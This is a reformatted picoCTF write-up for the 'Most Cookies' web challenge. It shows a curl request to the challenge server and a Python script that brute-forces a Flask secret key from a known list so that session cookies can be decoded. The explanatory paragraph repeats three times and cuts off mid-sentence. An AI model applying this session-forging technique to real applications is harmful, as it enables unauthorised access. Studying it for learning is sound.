# Most Cookies

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6AF5AF49286F5CD7`
> Repository: Dvd848/CTFs
> Original path: 2021_picoCTF/Most_Cookies.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_picoCTF/Most_Cookies.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** 

## Description

Alright, enough of using my own encryption. Flask session cookies should be plenty secure!

## Concept

Alright, enough of using my own encryption. Flask session cookies should be plenty secure!

## Objective

Reproduce the documented solution for Most Cookies and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl, python, file

## Phases

### exploitation: Solution

From the server source code we can see that if we want to get the flag, we need to access the /display endpoint with our cookie containing very_auth=admin. However, very_auth is set by the /search endpoint to a cookie name, as long as the name exists in the cookie_names whitelist. Flask session cookies are integrity-protected using a secret key, so we can't just change them. However, we can see that the application's secret key is chosen from a list of known cookie names: Let's get our hands on

```python
cookie_names = ["snickerdoodle", "chocolate chip", "oatmeal raisin", "gingersnap", "shortbread", "peanut butter", "whoopie pie", "sugar", "molasses", "kiss", "biscotti", "butter", "spritz", "snowball", "drop", "thumbprint", "pinwheel", "wafer", "macaroon", "fortune", "crinkle", "icebox", "gingerbread", "tassie", "lebkuchen", "macaron", "black and white", "white chocolate macadamia"]
app.secret_key = random.choice(cookie_names)
```

### exploitation: Solution (command 2)

From the server source code we can see that if we want to get the flag, we need to access the /display endpoint with our cookie containing very_auth=admin. However, very_auth is set by the /search endpoint to a cookie name, as long as the name exists in the cookie_names whitelist. Flask session cookies are integrity-protected using a secret key, so we can't just change them. However, we can see that the application's secret key is chosen from a list of known cookie names: Let's get our hands on

```bash
┌──(user@kali)-[/media/sf_CTFs/pico/Most_Cookies]
└─$ curl 'http://mercury.picoctf.net:18835/search' --data-raw 'name=snickerdoodle' -v -s 2>&1 | grep Set-Cookie
< Set-Cookie: session=eyJ2ZXJ5X2F1dGgiOiJzbmlja2VyZG9vZGxlIn0.YGjJkQ.5t60jNE5kbjq2cv4ieuRUpjyA40; HttpOnly; Path=/
```

### exploitation: Solution (command 3)

From the server source code we can see that if we want to get the flag, we need to access the /display endpoint with our cookie containing very_auth=admin. However, very_auth is set by the /search endpoint to a cookie name, as long as the name exists in the cookie_names whitelist. Flask session cookies are integrity-protected using a secret key, so we can't just change them. However, we can see that the application's secret key is chosen from a list of known cookie names: Let's get our hands on

```python
import manageFlaskSession
import requests

from unittest.mock import patch, mock_open
with patch("builtins.open", mock_open(read_data="dummy_flag")):
    import server

res = requests.post("http://mercury.picoctf.net:18835/search", data={"name": "snickerdoodle"})
server_cookie = res.cookies["session"]

print(f"Server cookie: {server_cookie}")

for cookie in server.cookie_names:
    try:
        out = manageFlaskSession.decodeFlaskCookie(cookie, server_cookie)
        print(f"Found correct key: {cookie}, contents = {out}")
        break
    except Exception:
        pass
```

## Source

- Repository: `Dvd848/CTFs`
- Path: `2021_picoCTF/Most_Cookies.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_picoCTF/Most_Cookies.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
